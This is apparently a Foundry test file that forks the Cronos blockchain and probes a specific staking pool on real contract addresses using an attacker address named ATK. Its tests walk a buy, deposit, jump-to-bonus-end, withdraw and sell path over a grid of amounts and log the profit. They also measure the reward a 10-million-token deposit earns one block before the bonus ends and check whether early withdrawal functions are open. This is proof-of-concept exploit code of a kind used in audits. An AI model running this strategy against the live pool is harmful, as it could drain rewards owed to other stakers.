// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
interface IERC20z { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); }
interface IRouterz { function swapExactTokensForTokens(uint256,uint256,address[] calldata,address,uint256) external returns(uint256[] memory); }
interface ISCZ {
    function deposit(uint256) external;
    function withdraw(uint256) external;
    function getPendingReward(address) external view returns(uint256);
    function totalStaked() external view returns(uint256);
    function bonusEndBlock() external view returns(uint256);
}
interface IVVSV3Router {
    struct ExactInputSingleParams { address tokenIn; address tokenOut; uint24 fee; address recipient; uint256 deadline; uint256 amountIn; uint256 amountOutMinimum; uint160 sqrtPriceLimitX96; }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}
contract EX54Route is Test {
    uint256 constant PIN = 113361692;
    address constant ATK = address(0xA11CE);
    address constant POOL = 0xc3c0E4CD5aA51090bd73cC07E6ecC48Aca6d8c68;
    address constant SINGLE = 0x0804702a4E749d39A35FDe73d1DF0B1f1D6b8347;
    address constant USDC_B = 0xc21223249CA28397B4B6541dfFaEcC539BfF0c59;
    address constant USDC_N = 0x3D7F2C478aAfdB65542BCB44bCeeC05849999d2D;
    address constant ROUTER = 0x145863Eb42Cf62847A6Ca784e6416C1682b1b2Ae;
    address constant V3ROUTER = 0x88d6757C6303f94B11Bfd23087383e871B938780;
    function setUp() public { vm.createSelectFork("https://cronos.drpc.org", PIN); }

    function swapV3(address tin,address tout,uint256 amt) internal returns(uint256) {
        IERC20z(tin).approve(V3ROUTER,type(uint256).max);
        return IVVSV3Router(V3ROUTER).exactInputSingle(IVVSV3Router.ExactInputSingleParams({
            tokenIn:tin,tokenOut:tout,fee:100,recipient:ATK,deadline:block.timestamp,amountIn:amt,amountOutMinimum:0,sqrtPriceLimitX96:0
        }));
    }

    function test_V3SwapRoundtrip() public {
        deal(USDC_N,ATK,500e6,false);
        vm.startPrank(ATK,ATK);
        uint256 b=swapV3(USDC_N,USDC_B,500e6);
        emit log_named_uint("native_to_bridged_out",b);
        uint256 n=swapV3(USDC_B,USDC_N,IERC20z(USDC_B).balanceOf(ATK));
        emit log_named_uint("bridged_to_native_out",n);
        emit log_named_int("roundtrip_delta",int256(n)-int256(500e6));
        vm.stopPrank();
    }

    function fullPath(uint256 spendNative) internal returns(int256 profit,uint256 finalNative,uint256 bought,uint256 pending,uint256 bridgedOut) {
        uint256 snap=vm.snapshotState();
        deal(USDC_N,ATK,spendNative,false);
        vm.startPrank(ATK,ATK);
        uint256 bridged=swapV3(USDC_N,USDC_B,spendNative);
        IERC20z(USDC_B).approve(ROUTER,type(uint256).max);
        address[] memory pathBuy=new address[](2); pathBuy[0]=USDC_B; pathBuy[1]=SINGLE;
        IRouterz(ROUTER).swapExactTokensForTokens(bridged,0,pathBuy,ATK,block.timestamp);
        bought=IERC20z(SINGLE).balanceOf(ATK);
        IERC20z(SINGLE).approve(POOL,type(uint256).max);
        ISCZ(POOL).deposit(bought);
        uint256 end=ISCZ(POOL).bonusEndBlock();
        vm.roll(end);
        vm.warp(block.timestamp + 2115000);
        pending=ISCZ(POOL).getPendingReward(ATK);
        ISCZ(POOL).withdraw(bought);
        uint256 sa=IERC20z(SINGLE).balanceOf(ATK);
        IERC20z(SINGLE).approve(ROUTER,type(uint256).max);
        address[] memory pathSell=new address[](2); pathSell[0]=SINGLE; pathSell[1]=USDC_B;
        IRouterz(ROUTER).swapExactTokensForTokens(sa,0,pathSell,ATK,block.timestamp);
        bridgedOut=IERC20z(USDC_B).balanceOf(ATK);
        finalNative=swapV3(USDC_B,USDC_N,bridgedOut);
        vm.stopPrank();
        profit=int256(finalNative)-int256(spendNative);
        vm.revertToState(snap);
    }

    function test_FullPathGrid() public {
        uint256[6] memory xs=[uint256(100e6),200e6,300e6,400e6,490e6,500e6];
        for(uint i;i<xs.length;i++){
            (int256 p,uint256 fn,uint256 b,uint256 pend,uint256 bo)=fullPath(xs[i]);
            emit log_named_uint("spend_native",xs[i]);
            emit log_named_int("  profit_native",p);
            emit log_named_uint("  final_native",fn);
            emit log_named_uint("  pending",pend);
        }
    }

    function test_PendingAtEnd() public {
        uint256 snap=vm.snapshotState();
        deal(SINGLE,ATK,10_000_000e18,false);
        vm.startPrank(ATK,ATK);
        IERC20z(SINGLE).approve(POOL,type(uint256).max);
        ISCZ(POOL).deposit(10_000_000e18);
        uint256 end=ISCZ(POOL).bonusEndBlock();
        vm.roll(end);
        uint256 pEnd=ISCZ(POOL).getPendingReward(ATK);
        ISCZ(POOL).withdraw(10_000_000e18);
        uint256 bal=IERC20z(SINGLE).balanceOf(ATK);
        vm.stopPrank();
        emit log_named_uint("pending_at_end",pEnd);
        emit log_named_uint("withdraw_bal",bal);
        vm.revertToState(snap);
    }

    function test_OneBlockReward() public {
        uint256 snap=vm.snapshotState();
        deal(SINGLE,ATK,10_000_000e18,false);
        vm.startPrank(ATK,ATK);
        IERC20z(SINGLE).approve(POOL,type(uint256).max);
        uint256 end=ISCZ(POOL).bonusEndBlock();
        vm.roll(end-1);
        ISCZ(POOL).deposit(10_000_000e18);
        vm.roll(end);
        uint256 p1=ISCZ(POOL).getPendingReward(ATK);
        vm.stopPrank();
        emit log_named_uint("pending_1block_10M",p1);
        vm.revertToState(snap);
    }

    function test_LockFunctions() public {
        uint256 snap=vm.snapshotState();
        deal(SINGLE,ATK,1000e18,false);
        vm.startPrank(ATK,ATK);
        IERC20z(SINGLE).approve(POOL,type(uint256).max);
        ISCZ(POOL).deposit(1000e18);
        (bool a,bytes memory ra)=POOL.call(abi.encodeWithSignature("withdrawAll()"));
        (bool b,bytes memory rb)=POOL.call(abi.encodeWithSignature("emergencyWithdraw()"));
        emit log_named_uint("withdrawAll_early_ok",a?1:0);
        emit log_named_bytes("withdrawAll_early_ret",ra);
        emit log_named_uint("emergency_early_ok",b?1:0);
        emit log_named_bytes("emergency_early_ret",rb);
        vm.stopPrank();
        vm.revertToState(snap);
    }
}
